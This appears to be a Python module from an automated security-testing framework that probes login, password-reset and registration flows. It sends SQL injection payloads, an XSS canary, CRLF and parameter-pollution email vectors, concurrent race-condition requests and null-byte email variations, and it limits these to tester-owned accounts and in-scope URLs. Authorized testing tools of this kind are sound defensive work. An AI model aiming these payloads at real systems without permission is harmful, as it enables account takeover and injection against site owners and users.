"""Flows agent — authentication-flow attacks from the methodology.

All probes use accounts/emails YOU own (config.auth), so these stay
within authorized-testing bounds while exercising real attack surface:

  * login SQLi + canary reflection     (own credentials, 3 payloads)
  * reset-password email parameter      (the full vector battery:
    pollution                            duplicates, separators,
                                         CRLF cc/bcc, JSON arrays)
  * race condition                      (8 parallel requests on a
                                         config-supplied own-account
                                         state-changing endpoint)
  * registration email variations       (gated: %00/dots/+1/uppercase —
                                         the "duplicate registration"
                                         technique; off by default)
"""
from __future__ import annotations

import json as _json
import re
from concurrent.futures import ThreadPoolExecutor

from agents.base import Agent
from core.state import Finding
from agents.vuln_agent import SQLI_ERROR_MARKERS

XSS_CANARY = 'bh\\"\'<mark>xss</mark>'

LOGIN_SQLI_PAYLOADS = [
    "' or '1'='1",
    "' or sleep(3)#--",
    "admin'--",
]

# Email parameter pollution vectors (methodology scenario 17 + section 2).
# victim = own base address, attacker = own +alias address.
def pollution_vectors(victim: str, attacker: str):
    form = [
        f"email={victim}&email={attacker}",
        f"email={attacker}&email={victim}",
        f"email={victim}%20email={attacker}",
        f"email={victim}|email={attacker}",
        f"email={victim}%0a%0dcc:email={attacker}",
        f"email={victim}%0a%0dbcc:email={attacker}",
        f"email=\"{victim}\",email=\"{attacker}",
        f"email={victim},{attacker}",
    ]
    json_bodies = [
        {"email": [victim, attacker]},
        {"email": victim, "email": attacker},
    ]
    return form, json_bodies


class FlowsAgent(Agent):
    name = "flows"
    RACE_REQUESTS = 8

    def run(self, **kwargs) -> dict:
        before = self.ctx.state.finding_count()
        self.test_login_sqli()
        self.test_reset_email_pollution()
        self.test_race_condition()
        self.test_registration_variations()
        new = self.ctx.state.finding_count() - before
        self.log(f"flows done: {new} new findings")
        return self._summary(new_findings=new)

    # ------------------------------------------------------------------
    # helpers
    # ------------------------------------------------------------------

    def _own_emails(self):
        auth = self.ctx.config.auth or {}
        base = auth.get("test_email", "")
        if not base or "@" not in base:
            return None, None
        local, _, domain = base.partition("@")
        alias = f"{local}+victim@{domain}"
        return base, alias

    def _reset_urls(self):
        """Reset/forgot endpoints: discovered URLs plus common guesses on
        every live host root (the crawler only follows GET links, and
        reset endpoints are usually POST-only, so guessing fills the
        gap)."""
        urls = [u for u in self.ctx.state.urls()
                if any(w in u.lower() for w in
                       ("reset", "forgot", "recover", "password"))][:5]
        if not urls:
            guesses = ["/forgot-password", "/forgot", "/reset",
                       "/reset-password", "/api/forgot-password",
                       "/api/reset", "/auth/forgot"]
            from urllib.parse import urlsplit
            roots = set()
            for url in self.ctx.state.urls():
                parts = urlsplit(url)
                if parts.netloc:
                    roots.add(f"{parts.scheme}://{parts.netloc}")
            for root in sorted(roots)[:5]:
                for g in guesses:
                    candidate = root + g
                    if self.ctx.scope.check_url(candidate)[0]:
                        urls.append(candidate)
        return urls[:10]

    def _add(self, vuln_type, url, param, payload, evidence,
             severity, confidence):
        self.ctx.state.add_finding(Finding(
            vuln_type=vuln_type, url=url, param=param, payload=payload,
            evidence=evidence[:1200], severity=severity,
            confidence=confidence, status="new"))
        self.log(f"  [+] {vuln_type} candidate: {url[:90]}")

    # ------------------------------------------------------------------
    # 1. login panel: SQLi + canary (own credentials only)
    # ------------------------------------------------------------------

    def test_login_sqli(self):
        auth = self.ctx.config.auth or {}
        login_url = auth.get("login_url", "")
        email = auth.get("test_email", "")
        if not (login_url and email):
            self.log("login tests: auth.login_url/test_email missing "
                     "— skipped")
            return
        self.log(f"login panel tests on {login_url}")
        for payload in LOGIN_SQLI_PAYLOADS:
            try:
                resp = self.ctx.client.post(
                    login_url,
                    json={"email": email, "password": payload},
                    label=f"login-sql:{payload[:12]}")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            body = (resp.text or "")[:20000]
            for marker in SQLI_ERROR_MARKERS:
                if marker in body.lower():
                    self._add("sql_injection", login_url, "password",
                              payload,
                              f"SQL error marker in login response: "
                              f"{marker!r}; body: {body[:300]}",
                              "high", "high")
                    return           # confirmed; stop payloads
        # canary reflection in the login error path
        try:
            resp = self.ctx.client.post(
                login_url, json={"email": XSS_CANARY, "password": "x"},
                label="login-canary")
        except Exception:  # noqa: BLE001
            return
        if resp is not None and XSS_CANARY in (resp.text or ""):
            self._add("reflected_xss", login_url, "email", XSS_CANARY,
                      "canary reflected unescaped in login response",
                      "medium", "medium")

    # ------------------------------------------------------------------
    # 2. reset-password email parameter pollution
    # ------------------------------------------------------------------

    def test_reset_email_pollution(self):
        victim, attacker = self._own_emails()
        if not victim:
            self.log("email pollution: auth.test_email missing — skipped")
            return
        urls = self._reset_urls()
        if not urls:
            self.log("email pollution: no reset/forgot endpoints found")
            return
        self.log(f"email pollution: {len(urls)} endpoints, "
                 "both addresses are accounts you own")
        form_vectors, json_vectors = pollution_vectors(victim, attacker)
        for url in urls:
            # baseline: single legit request
            try:
                base = self.ctx.client.post(
                    url, json={"email": attacker}, label="reset-baseline")
            except Exception:  # noqa: BLE001
                continue
            if base is None or base.status_code == 404:
                continue           # dead guess or unreachable
            base_body = (base.text or "")[:2000]
            if victim in base_body:
                # response already discloses the other own-address;
                # treat as enumeration-ish baseline, not pollution
                continue
            for vector in form_vectors:
                self._pollution_probe(url, vector,
                                       {"Content-Type":
                                        "application/x-www-form-urlencoded"},
                                       victim, attacker, "form")
            for body in json_vectors:
                self._pollution_probe(
                    url, _json.dumps(body),
                    {"Content-Type": "application/json"},
                    victim, attacker, "json")

    def _pollution_probe(self, url, body, headers, victim, attacker,
                         style):
        try:
            resp = self.ctx.client.post(url, data=body.encode(),
                                        headers=headers,
                                        label=f"reset-pollution:{style}")
        except Exception:  # noqa: BLE001
            return
        if resp is None:
            return
        text = resp.text or ""
        both = victim in text and attacker in text
        if both:
            self._add(
                "email_param_pollution", url, "email", body[:120],
                f"server accepted {style} pollution and the response "
                f"references BOTH owned addresses (delivery to second "
                f"recipient likely); verify in your mailbox: "
                f"{text[:300]}",
                "medium", "medium")

    # ------------------------------------------------------------------
    # 3. race condition (bounded, own account, config-driven)
    # ------------------------------------------------------------------

    def test_race_condition(self):
        cfg = self.ctx.config
        race_url = (cfg.auth or {}).get("race_test_url", "")
        if not race_url:
            self.log("race condition: auth.race_test_url not set — "
                     "skipped (point it at an own-account state-changing "
                     "endpoint: coupon apply, like, follow, transfer)")
            return
        sessions = [s for s in self.ctx.state.sessions()
                    if s["label"] == "attacker"]
        if not sessions:
            self.log("race condition: no attacker session — skipped")
            return
        cookies = (sessions[0].get("data") or {}).get("cookies") or {}
        self.log(f"race condition: {self.RACE_REQUESTS} parallel requests "
                 f"on {race_url} (own account)")
        successes = []

        def fire(_):
            try:
                with self.ctx.client.cookie_scope(cookies):
                    resp = self.ctx.client.post(race_url, json={},
                                                label="race")
                return resp is not None and \
                    200 <= resp.status_code < 300
            except Exception:  # noqa: BLE001
                return False

        with ThreadPoolExecutor(max_workers=self.RACE_REQUESTS) as pool:
            successes = list(pool.map(fire, range(self.RACE_REQUESTS)))
        n_ok = sum(1 for s in successes if s)
        if n_ok > 1:
            self._add(
                "race_condition", race_url, "parallel", "",
                f"{n_ok}/{self.RACE_REQUESTS} identical state-changing "
                "requests succeeded concurrently (single-use action "
                "applied multiple times)",
                "high", "medium")
        else:
            self.log(f"race condition: {n_ok} success — no issue")

    # ------------------------------------------------------------------
    # 4. registration email variations (gated, off by default)
    # ------------------------------------------------------------------

    def test_registration_variations(self):
        auth = self.ctx.config.auth or {}
        register_url = auth.get("register_url", "")
        enabled = auth.get("test_email_variations", False)
        if not (register_url and enabled):
            self.log("registration variations: off (set auth."
                     "test_email_variations: true to probe %00/dots/+1/"
                     "case variations with your own address)")
            return
        email = auth.get("test_email", "")
        if not email:
            return
        local, _, domain = email.partition("@")
        variations = [
            f"{local}%00@{domain}", f"{local}@{domain}".upper(),
            f"{local}+1@{domain}", f"victim@attacker.com@{domain}",
        ]
        for variant in variations:
            try:
                resp = self.ctx.client.post(
                    register_url, json={"email": variant, "password":
                                        "BH-test!123456"},
                    label=f"reg-variation:{variant[:20]}")
            except Exception:  # noqa: BLE001
                continue
            if resp is None:
                continue
            body = (resp.text or "")[:500]
            # a variation that registers without "already exists" is the
            # pre-account-takeover signal
            if resp.status_code in (200, 201) and \
                    not re.search(r"exist|taken|already", body, re.I):
                self._add(
                    "email_variation_registration", register_url, "email",
                    variant,
                    f"variation {variant!r} accepted without an "
                    "'already registered' response — possible duplicate-"
                    f"account/pre-account-takeover path: {body[:200]}",
                    "medium", "low")
